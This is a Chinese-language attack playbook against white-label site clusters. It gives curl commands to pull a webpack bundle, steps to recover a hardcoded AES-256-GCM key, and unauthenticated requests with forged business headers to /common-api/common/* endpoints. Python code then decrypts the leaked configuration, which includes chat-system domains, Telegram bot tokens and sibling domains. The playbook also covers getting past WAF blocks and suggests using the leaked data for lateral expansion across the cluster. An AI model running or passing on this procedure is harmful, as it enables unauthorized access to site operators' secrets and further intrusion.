# 白标站群 `/common-api/common/*` 未授权配置泄露 + 前端硬编码 AES-256-GCM 密钥解密

## 适用面
自研白标站群前端（webpack bundle，字符串表 `gaga` base64 变体 + 数组轮转混淆），
后端统一网关路径前缀 `/common-api/common/`，响应体形如
`{"code":200,"message":"success","data":{"aes_data":"<base64url>"}}`。
同类站点通常共用同一把 `aes_data` 解密密钥（换站先重抓 bundle 复核）。

## 前置条件
- 无需任何账号 / Cookie / Token（纯未授权）。
- 必须带齐前端约定的业务头，否则网关直接拒绝（或缺字段时返回空/降级）：
  `version / source / business / timezone / business_code / language / content_language / device_id`
  （`business` 与 `business_code` 取值要按目标站前端里写的那一组，照抄 bundle 里的默认值）
- 本地有 node 或 python + pycryptodome 用于 AES-GCM 解密。

## Step 1 定位前端 bundle 与解混淆取密钥
```bash
BASE=https://<目标域名>
curl -sS "$BASE/" -o idx.html
JS=$(grep -oE '/js/app\.[a-f0-9]+\.js' idx.html | head -1); echo "$JS"
curl -sS "$BASE$JS" -o app.js
```
- 字符串表为自定义 base64 变体（材料中记为 `gaga`），且初始化时做了**数组轮转**
  （材料实例为 135 次）。先还原 base64 变体字符表 → 解出字符串数组 → 按轮转次数旋转 →
  再按索引取值。
- 直接看 JS 里含 `aes_data` / `AES-GCM` / `decrypt` 的调用点，顺着取索引常量。
- 材料实例：数组索引 `0x2b8b` 解出 `<AES_KEY_FROM_BUNDLE>`（32 字节 → AES-256-GCM）。

> 注意：**不要**假定密钥可复用。同族站 bundle hash 与密钥都可能变，必须重抓重解。

## Step 2 未授权打接口
```bash
H=(-H 'version: 1.0.0'
   -H 'source: <source>'
   -H 'business: <business>'
   -H 'timezone: +8'
   -H 'business_code: <business_code>'
   -H 'language: zh-cn'
   -H 'content_language: zh-cn'
   -H 'device_id: a1b2c3d4e5f67890'
   -H 'Content-Type: application/json'
   -H 'Origin: https://<目标域名>'
   -H 'Referer: https://<目标域名>/')

# 站点基础配置
curl -sS -X POST "${H[@]}" --data '' https://<目标域名>/common-api/common/getSiteSetting
# 站点客服/服务配置（含维护公告）
curl -sS -X POST "${H[@]}" --data '' https://<目标域名>/common-api/common/getSiteServiceConfig
# 小程序 / bot 配置
curl -sS -X POST "${H[@]}" --data '{}' https://<目标域名>/common-api/common/GetMiniappBotConfigList
```
命中判据：HTTP 200 且 body 里有
`{"code":200,"message":"success","data":{"aes_data":"..."}}`
（`aes_data` 为 base64url，无 padding 时需补齐）。

## Step 3 解密 aes_data（AES-256-GCM）
```python
import base64, json
from Crypto.Cipher import AES

KEY = b'<AES_KEY_FROM_BUNDLE>'   # 从 bundle 字符串表 0x2b8b 解出，32 字节

def dec(aes_data: str):
    s = aes_data.replace('-', '+').replace('_', '/')
    s += '=' * (-len(s) % 4)
    raw = base64.b64decode(s)
    iv, ct_tag = raw[:12], raw[12:]          # 前 12 字节 IV，末 16 字节为 GCM tag
    ct, tag = ct_tag[:-16], ct_tag[-16:]
    pt = AES.new(KEY, AES.MODE_GCM, nonce=iv).decrypt_and_verify(ct, tag)
    return json.loads(pt)

print(json.dumps(dec('<aes_data>'), ensure_ascii=False, indent=1))
```
node 等价写法：
`crypto.createDecipheriv('aes-256-gcm', KEY, iv)` → `setAuthTag(tag)` → `update(ct)+final()`。

## Step 4 判据与产出
解密成功 → 得到全站运营配置 JSON，典型字段：
- `customer`：客服聊天系统地址（内嵌 JSON 字符串，含 `domain` / `kefu_id` / `ent_id`）
- `share_link` / 备用域名：兄弟站/分享域名
- `tg_login_boot`：Telegram 登录引导，含 `url` / `token`（bot 数字 ID）/ `id`（bot 用户名）
- APP 下载地址、官方渠道、`vip` 开关等运营项

`getSiteServiceConfig` → 维护公告；`GetMiniappBotConfigList` → 小程序 bot 的
`no` / `id` / `h5_url`。

## 失败时的常见原因
1. **返回 code≠200 / message 为空**：业务头没带全，或 `business`/`business_code` 与目标不匹配
   → 回 bundle 里找那组默认头常量。
2. **`aes_data` 解不出 / MAC check failed**：先用错密钥（换站没重抓 bundle）；
   或 base64url 与 base64 混用未转换；或头部不是 12 字节 IV（试 16 字节 IV、末 16 字节 tag）。
3. **接口 404**：网关前缀不是 `/common-api/common/`，去 bundle 里 grep `common-api` 找真实前缀。
4. **WAF 拦截 / 403**：带上 `Origin`/`Referer` 与完整业务头；必要时降速。

## 关联后续动作
泄露出的客服系统域名 / bot token / 备用域名可直接用于站群横向扩面；
`device_id` 固定后部分接口会做会话绑定，横向时注意。